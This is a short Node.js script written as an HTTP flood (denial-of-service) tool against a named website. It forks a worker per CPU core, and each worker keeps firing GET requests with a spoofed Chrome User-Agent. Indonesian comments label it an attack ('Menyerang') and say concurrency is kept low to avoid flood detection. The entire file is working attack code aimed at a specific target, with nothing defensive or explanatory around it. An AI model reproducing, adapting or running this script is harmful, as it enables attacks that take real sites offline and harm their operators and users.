            const http = require('http');
            const https = require('https');
            const cluster = require('cluster');
            const os = require('os');

            const TARGET = 'https://starfalleconomy.biz.id';
            const parsed = new URL(TARGET);
            const requester = parsed.protocol === 'https:' ? https : http;

            const CONCURRENCY = 100; // Dikurangi agar tidak terdeteksi bot/flood instan
            let requestCount = 0;

            if (cluster.isMaster) {
                console.log(`Menyerang: ${TARGET}`);
                for (let i = 0; i < os.cpus().length; i++) cluster.fork();
                setInterval(() => {
                    console.log(`Total Requests Sent: ${requestCount}`);
                }, 1000);
            } else {
                function sendRequest() {
                    const options = {
                        hostname: parsed.hostname,
                        path: parsed.pathname + parsed.search,
                        method: 'GET',
                        headers: {
                            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
                            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
                            'Connection': 'keep-alive'
                        }
                    };

                    const req = requester.request(options, (res) => {
                        requestCount++;
                        res.resume();
                        sendRequest();
                    });

                    req.on('error', () => {
                        setTimeout(sendRequest, 500);
                    });
                    req.end();
                }

                for (let i = 0; i < (CONCURRENCY / os.cpus().length); i++) {
                    sendRequest();
                }
            }